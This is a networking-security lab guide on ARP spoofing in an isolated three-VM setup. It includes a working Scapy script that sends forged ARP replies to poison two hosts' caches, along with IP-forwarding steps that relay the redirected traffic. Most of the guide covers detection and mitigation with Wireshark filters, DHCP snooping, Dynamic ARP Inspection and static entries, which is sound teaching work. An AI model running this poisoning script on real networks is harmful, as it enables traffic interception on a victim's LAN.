---
title: ARP Spoofing Lab
aliases:
  - ARP Poisoning Lab
  - ARP Cache Poisoning Exercise
tags:
  - network-security
  - network-attacks
  - arp
  - lab
type: lab
status: reviewed
created: 2026-11-23
updated: 2026-11-23
---

# ARP Spoofing Lab

> [!info]+ Key idea
>
> ARP spoofing (also called ARP cache poisoning) is the act of sending a forged Address Resolution Protocol reply so a victim associates an IP address with the attacker's MAC address. In this lab you poison two virtual machines you own, watch their traffic redirect through a third VM, then detect the forgery and stop it with Dynamic ARP Inspection and static neighbour entries.

## Title

ARP spoofing between isolated VMs: poisoning a neighbour cache, observing the redirection, then detecting and preventing it with DAI and static ARP entries.

## Objective

By the end of this lab you will be able to:

1. Explain why ARP is trust-based and what makes spoofing possible on a broadcast domain.
2. Build an isolated three-VM lab on `192.168.56.0/24` and take snapshots before any attack step.
3. Send a single forged ARP reply with Scapy and observe the victim's neighbour cache change.
4. Capture the forged frames and identify them with a Wireshark display filter.
5. Detect the attack with duplicate-IP/ARP monitoring and mitigate it with DHCP snooping plus Dynamic ARP Inspection (DAI), and with static neighbour entries.

The theory behind this exercise is in [[ARP-Spoofing]], [[ARP-Poisoning]], and [[ARP]].

## Difficulty

Beginner to intermediate. You need basic Linux networking, the ability to run a Python script, and comfort reading a packet list in Wireshark. No prior offensive security experience is assumed.

## Learning Outcomes

After completing this lab you should be able to describe the ARP request/reply exchange field by field, explain how a gratuitous or forged reply is accepted without authentication, demonstrate the effect on two lab VMs, write a detection filter, and configure two independent defences. You should also be able to explain why ARP spoofing is confined to a single broadcast domain and why it is usually a stepping stone to a man-in-the-middle (MITM) attack rather than an end in itself.

## Prerequisites

- Networking fundamentals from `01-Networking-Fundamentals/`: [[ARP]], [[IP]], [[Subnetting-Fundamentals]], and [[OSI-Model]].
- Understanding of the Ethernet frame (destination MAC, source MAC, EtherType) and the difference between an IP address and a MAC address.
- Basic Python 3 syntax: importing a module, calling a function, and reading variables.
- Basic Linux commands: `ip`, `sudo`, `ping`, and command-line package installation.

No cryptography or wireless knowledge is required.

## Required Tools

- Three Linux VMs (Ubuntu 24.04 LTS assumed) on a VirtualBox or VMware host-only network. Never bridged to a production network.
- Python 3.11+ with `scapy` installed inside a virtual environment (`python3 -m venv` and `pip install scapy`).
- `iproute2` (`ip` command), `tcpdump`, and Wireshark or TShark.
- Optional: `arpwatch` for detection; a Cisco IOS 15.x image in Packet Tracer or GNS3 for the DAI mitigation example.
- Dummy lab credentials only: user `labuser`, password `Lab-Only-Password-123`.

## Lab Environment

> [!warning]+ Isolation is mandatory
>
> Use VirtualBox or VMware with an internal or host-only network. Take a snapshot of every VM before starting. Use only the private range `192.168.56.0/24`. Use the dummy credentials `labuser` / `Lab-Only-Password-123`. Never target a public IP address, a real gateway, a neighbour's machine, or any third-party system. If a VM is accidentally bridged to a real network, power it off immediately and restore the snapshot.

Assumed setup:

- Host machine with virtualisation software; guest VMs connected to one host-only adapter named `intnet`.
- All three VMs have a static IP in `192.168.56.0/24`, netmask `255.255.255.0`.
- No default route to the internet is required; this lab is entirely local.
- Snapshot name before attack: `arp-lab-clean`.

## Network Topology

Three VMs share one broadcast domain. Victim A and Victim B normally talk directly. After poisoning, both send frames to the attacker's MAC while still using each other's IP addresses.

```mermaid
flowchart LR
    subgraph BEFORE["Normal state"]
        VA1["Victim A<br/>192.168.56.20"] -->|"ARP: who has .30?"| VB1["Victim B<br/>192.168.56.30"]
        VB1 -->|"reply: .30 is at MAC-B"| VA1
    end
    subgraph AFTER["After poisoning"]
        VA2["Victim A .20"] -->|"frames to MAC-ATTACKER"| ATK["Attacker .10"]
        ATK -->|"relayed frames to MAC-B"| VB2["Victim B .30"]
        VB2 --> ATK
        ATK --> VA2
    end
```

The key detail in the lower half is that the IP source and destination addresses never change; only the Ethernet destination MAC is replaced by the attacker's MAC. That is why the attack is invisible at Layer 3 unless you inspect ARP or MAC-to-IP bindings.

## IP Addressing Plan

| Role | Hostname | IP address | MAC (example) | Notes |
|---|---|---|---|---|
| Attacker | `attack-vm` | `192.168.56.10` | `08:00:27:AA:00:10` | Runs Scapy, relays with IP forwarding |
| Victim A | `victim-a` | `192.168.56.20` | `08:00:27:BB:00:20` | Sends ping / TCP to Victim B |
| Victim B | `victim-b` | `192.168.56.30` | `08:00:27:CC:00:30` | Passive responder |
| Broadcast | — | `192.168.56.255` | `FF:FF:FF:FF:FF:FF` | ARP request destination |

The MAC addresses are illustrative; read the real ones with `ip link show` on each VM before filling this table in your notes.

## Safety Requirements

- Keep all three VMs on the host-only adapter. Do not enable NAT or bridged networking during this lab.
- Take and verify snapshots before the first forged packet. A snapshot is a rollback point, not a backup you can trust until you have restored it once.
- Send exactly one forged ARP reply per target (`count=1`). Do not run a continuous poisoning loop and do not use a flooding tool.
- Do not collect real credentials, do not redirect a real default gateway, and do not access the internet from the victims during the exercise.
- Restore snapshots at the end. Never reuse a lab technique on a network you do not own or administer.

## Initial Configuration

Assign static addresses and confirm basic connectivity. On each VM, replace the interface name if yours differs (`ip link show` lists interfaces).

On `attack-vm`:

```bash
# Purpose: set the attacker's lab address and bring the interface up.
sudo ip addr add 192.168.56.10/24 dev enp0s8
sudo ip link set enp0s8 up
ip addr show dev enp0s8
```

Purpose: `ip addr add` assigns an address and prefix length; `ip link set ... up` activates the interface; `ip addr show` verifies. Requires root (`sudo`). Expected output shows `inet 192.168.56.10/24`. A common error is `Cannot find device` — check the interface name with `ip link show`.

Repeat with `.20` on `victim-a` and `.30` on `victim-b`, adjusting the address. Verify from `victim-a`:

```bash
# Purpose: confirm both victims can reach each other before the attack.
ping -c 2 192.168.56.30
ip neigh show
```

`ping -c 2` sends two ICMP echo requests (not a flood). `ip neigh show` prints the neighbour cache; before any traffic it should be empty, after the ping it lists `192.168.56.30` with a `REACHABLE` state and the real MAC of Victim B. On Windows the equivalent is `arp -a`.

Install Scapy on the attacker inside a virtual environment:

```bash
# Purpose: create an isolated Python environment and install Scapy.
python3 -m venv ~/arp-lab-venv
source ~/arp-lab-venv/bin/activate
python -m pip install scapy
python -c "import scapy; print(scapy.__version__)"
```

The virtual environment keeps Scapy out of the system Python. Expected output is a version string such as `2.5.0`. If `pip` is missing, install `python3-venv` with `sudo apt install python3-venv`.

## Step-by-Step Procedure

1. On `victim-a`, record the normal neighbour entry: `ip neigh show` should map `192.168.56.30` to the MAC of Victim B.
2. On `attack-vm`, start a capture: `sudo tcpdump -i enp0s8 -w ~/arp-before.pcap arp`. This writes only ARP frames to a file for later analysis.
3. On `victim-a`, ping `192.168.56.30` once so an ARP exchange is captured.
4. On `attack-vm`, run the single-packet poisoning script (see Scripts). It sends one forged ARP reply to each victim.
5. On `victim-a` and `victim-b`, run `ip neigh show` again. Both should now map the other victim's IP to the attacker's MAC.
6. On `attack-vm`, enable forwarding with `sudo sysctl -w net.ipv4.ip_forward=1` so relayed traffic is not silently dropped. This is a lab-only change and is reverted in Cleanup.
7. From `victim-a`, ping `192.168.56.30` three times. On the attacker, run `sudo tcpdump -i enp0s8 -w ~/arp-after.pcap icmp` and confirm the ICMP requests arrive with the attacker's MAC as destination.
8. Detection exercise: open `arp-after.pcap` and `arp-before.pcap` in Wireshark, apply the filters in Commands, and identify the forged reply.
9. Mitigation exercise A: on Cisco IOS (Packet Tracer/GNS3), configure DHCP snooping and DAI so a forged reply on an untrusted port is dropped.
10. Mitigation exercise B: on the Linux victims, add permanent neighbour entries with `ip neigh add ... nud permanent` and repeat step 5 — the forged reply should no longer change the cache.

## Commands

| Command | Purpose | Syntax and key flags | Privileges | Expected output / errors |
|---|---|---|---|---|
| `ip neigh show` | Print the ARP/neighbour cache | `ip neigh show [dev IFACE]`; `show` lists entries | None | Lines like `192.168.56.30 dev enp0s8 lladdr 08:00:27:CC:00:30 REACHABLE` |
| `ip neigh add` | Create a permanent (static) entry | `ip neigh add IP lladdr MAC dev IFACE nud permanent`; `nud permanent` means "neighbour unreachability detection: never expire" | `sudo` | No output on success; `RTNETLINK answers: File exists` if the entry already exists — delete first with `ip neigh del` |
| `tcpdump -i IFACE -w FILE arp` | Capture ARP frames to disk | `-i` selects interface, `-w` writes a PCAP, `arp` is a capture filter | `sudo` | `listening on enp0s8, link-type EN10MB` then a packet count on Ctrl-C |
| `sudo sysctl -w net.ipv4.ip_forward=1` | Enable IPv4 forwarding so the attacker can relay | `-w` writes a runtime value | `sudo` | `net.ipv4.ip_forward = 1`; `permission denied` without root |
| `wireshark FILE` | Open a capture for inspection | GUI; use the display filter bar | User | Packet list, details, and bytes panes |
| `tshark -r FILE -Y FILTER -T fields -e FIELD` | Print selected packet fields | `-r` reads a file, `-Y` is a display filter, `-T fields -e` extracts fields | User | One line per matching packet |
| Cisco `ip dhcp snooping` | Enable DHCP snooping globally | Enter global configuration mode first | Privileged EXEC | No output; verify with `show ip dhcp snooping` |
| Cisco `ip arp inspection vlan 1` | Enable DAI on a VLAN | Requires a DHCP snooping binding table | Privileged EXEC | Verify with `show ip arp inspection` |

Verification after each command is simply reading its output: the cache must show the attacker MAC after step 4, the PCAP must contain the forged reply, and DAI must report dropped packets on the untrusted port.

## Scripts

This script sends one forged ARP reply to each victim. Save as `~/arp_poison_once.py` on the attacker. It does not loop and does not flood.

```python
#!/usr/bin/env python3
# Authorized lab use only: sends two single forged ARP replies.
from scapy.all import ARP, send

ATTACKER_IP = "192.168.56.10"
VICTIM_A_IP = "192.168.56.20"
VICTIM_B_IP = "192.168.56.30"
VICTIM_A_MAC = "08:00:27:BB:00:20"
VICTIM_B_MAC = "08:00:27:CC:00:30"

# op=2 is an ARP reply. hwsrc defaults to this VM's real MAC.
# Telling A that B's IP lives at our MAC poisons A's cache.
send(ARP(op=2, pdst=VICTIM_A_IP, hwdst=VICTIM_A_MAC,
         psrc=VICTIM_B_IP, hwsrc="08:00:27:AA:00:10"), count=1)
# Telling B that A's IP lives at our MAC poisons B's cache.
send(ARP(op=2, pdst=VICTIM_B_IP, hwdst=VICTIM_B_MAC,
         psrc=VICTIM_A_IP, hwsrc="08:00:27:AA:00:10"), count=1)
print("Sent two single forged ARP replies (lab only).")
```

Explanation: `op=2` sets the ARP opcode to "reply". `pdst`/`hwdst` are the target IP and MAC (the victim). `psrc`/`hwsrc` are the claimed IP and MAC; by claiming the other victim's IP with the attacker's MAC, each victim redirects traffic. `count=1` is deliberate: a single packet is enough to poison a cache and keeps the exercise non-destructive. Expected output is two "Sent 1 packets" lines from Scapy plus the print statement. If you see `Permission denied`, run with `sudo` inside the activated virtual environment, or grant raw-socket capability.

## Expected Output

On `victim-a` after the script, `ip neigh show` should resemble this (illustrative output, Linux `iproute2` 6.x):

```text
192.168.56.30 dev enp0s8 lladdr 08:00:27:AA:00:10 REACHABLE
192.168.56.10 dev enp0s8 lladdr 08:00:27:AA:00:10 STALE
```

The first line is the important one: `192.168.56.30` now resolves to the attacker's MAC `08:00:27:AA:00:10` instead of `08:00:27:CC:00:30`. On the attacker, the ICMP capture should show requests for `192.168.56.30` addressed to the attacker's MAC. If the cache does not change, the victims may have static entries or the forged packet used the wrong interface MAC; check `ip link show` on the attacker.

## Packet-Level Explanation

ARP is defined by RFC 826 and operates at the boundary of Layer 2 and Layer 3. A reply is an Ethernet frame with EtherType `0x0806` and the following payload.

| ARP field | Size (bytes) | Normal value | Forged value in this lab |
|---|---|---|---|
| Hardware type | 2 | `0x0001` (Ethernet) | unchanged |
| Protocol type | 2 | `0x0800` (IPv4) | unchanged |
| Hardware length | 1 | `6` | unchanged |
| Protocol length | 1 | `4` | unchanged |
| Opcode | 2 | `2` (reply) | `2` (reply, unsolicited) |
| Sender hardware address | 6 | true MAC of sender | attacker MAC |
| Sender protocol address | 4 | true IP of sender | other victim's IP |
| Target hardware address | 6 | victim MAC | victim MAC |
| Target protocol address | 4 | victim IP | victim IP |

The abuse is straightforward: RFC 826 does not require the receiver to have sent a request, and it specifies that a reply updates the cache. The forged packet therefore overwrites a correct binding with a false one. At the Ethernet layer, the frame's destination MAC is the victim's unicast address and the source MAC is the attacker's, so a switch forwards it normally; nothing about the frame is malformed.

Detection looks for two signals: the same IP address appearing with two different MAC addresses over time, and ARP replies that were not preceded by a request from that host. Mitigation at the switch (DAI) checks every ARP reply against the DHCP snooping binding database, which records which MAC received which IP on which trusted port. A forged reply from an untrusted port fails that check and is dropped before it reaches the victim.

## Security Analysis

The root cause is that ARP has no authentication: any host on the broadcast domain can claim any IP-to-MAC mapping, and receivers cache the claim. The prerequisite is Layer 2 adjacency — you must be on the same VLAN or broadcast domain — which limits the attack's reach but also makes it dangerous inside a flat corporate LAN. The impact ranges from traffic interception (confidentiality loss) to denial of service if the attacker maps a gateway to a nonexistent MAC.

DAI plus DHCP snooping is the standard switch-level defence because it anchors ARP claims to the DHCP lease database. Its limitation is that it requires DHCP snooping to be operational and trusted ports to be configured correctly; static-IP hosts need static binding entries. Static neighbour entries on end hosts are a simpler defence for a small lab, but they do not scale and can break when legitimate hardware is replaced. Longer-term defences include network segmentation to shrink broadcast domains and encrypted, authenticated protocols (TLS) so intercepted traffic is not readable even if redirection succeeds.

## Verification

Your lab is successful when all of the following hold:

- `ip neigh show` on both victims maps the other victim's IP to the attacker's MAC.
- The attacker's ICMP capture contains victim-to-victim traffic with the attacker's MAC as the Layer 2 destination.
- Wireshark's `arp.duplicate-address-detected` filter flags the forged reply.
- After enabling DAI on an untrusted switch port, `show ip arp inspection` counts dropped ARP packets and the victim caches stop changing.
- After adding a static neighbour entry on a victim, re-running the script leaves the entry unchanged.

## Troubleshooting

| Symptom | Likely cause | Fix |
|---|---|---|
| Cache never changes | Wrong `hwsrc` MAC in the script | Read the attacker's real MAC with `ip link show` and update the script |
| `NUD permanent` entry resists change | You already applied the mitigation | Delete it with `ip neigh del 192.168.56.30 dev enp0s8` before retesting |
| Ping fails after poisoning | IP forwarding is disabled | Set `net.ipv4.ip_forward=1` on the attacker |
| `tcpdump` shows no packets | Wrong interface or VM on NAT instead of host-only | Check `ip link show` and VirtualBox network settings |
| DAI drops all ARP, including legitimate | DHCP snooping binding table empty or uplink not trusted | Verify `show ip dhcp snooping binding` and mark the uplink `ip dhcp snooping trust` |

## Cleanup

1. On the attacker, restore forwarding: `sudo sysctl -w net.ipv4.ip_forward=0`.
2. On each victim, remove static entries if added: `sudo ip neigh del 192.168.56.30 dev enp0s8` (and the reverse on Victim B).
3. Delete the virtual environment and PCAPs if you do not need them for a report: `rm -rf ~/arp-lab-venv ~/arp-before.pcap ~/arp-after.pcap`.
4. Shut down all three VMs and restore the `arp-lab-clean` snapshot. Confirm the MAC-to-IP mappings are back to normal with `ip neigh show` after rebooting.
5. In Packet Tracer/GNS3, remove the DAI configuration or close the project without saving if you want a clean starting point.

## Questions

1. Why does ARP spoofing not work across a router into a different subnet?
2. What field in the forged reply carries the false binding, and which field identifies the victim?
3. Why is a single forged packet often enough, and what would make it ineffective?
4. How does DHCP snooping make DAI possible? What happens if a host uses a static IP?
5. Why does TLS still protect a user even after a successful ARP redirection?

## References

- [RFC 826: Ethernet Address Resolution Protocol](https://www.rfc-editor.org/rfc/rfc826) — IETF, 1982. Accessed 2026-11-23.
- [Cisco: Dynamic ARP Inspection Configuration Guide](https://www.cisco.com/c/en/us/td/docs/switches/lan/catalyst3560/software/release/12-2_55_se/configuration/guide/scg3560/swdynarp.html) — Cisco Systems, IOS 12.2/15.x era documentation. Accessed 2026-11-23.
- [Scapy documentation](https://scapy.readthedocs.io/en/latest/) — Scapy project, current. Accessed 2026-11-23.
- [Wireshark User Guide: ARP](https://www.wireshark.org/docs/wsug_html_chunked/) — Wireshark, current. Accessed 2026-11-23.
- [NIST SP 800-41 Rev. 1: Guidelines on Firewalls and Firewall Policy](https://doi.org/10.6028/NIST.SP.800-41r1) — NIST, 2009. Accessed 2026-11-23.
- [iproute2 `ip` man page](https://man7.org/linux/man-pages/man8/ip.8.html) — Linux man-pages project, current. Accessed 2026-11-23.
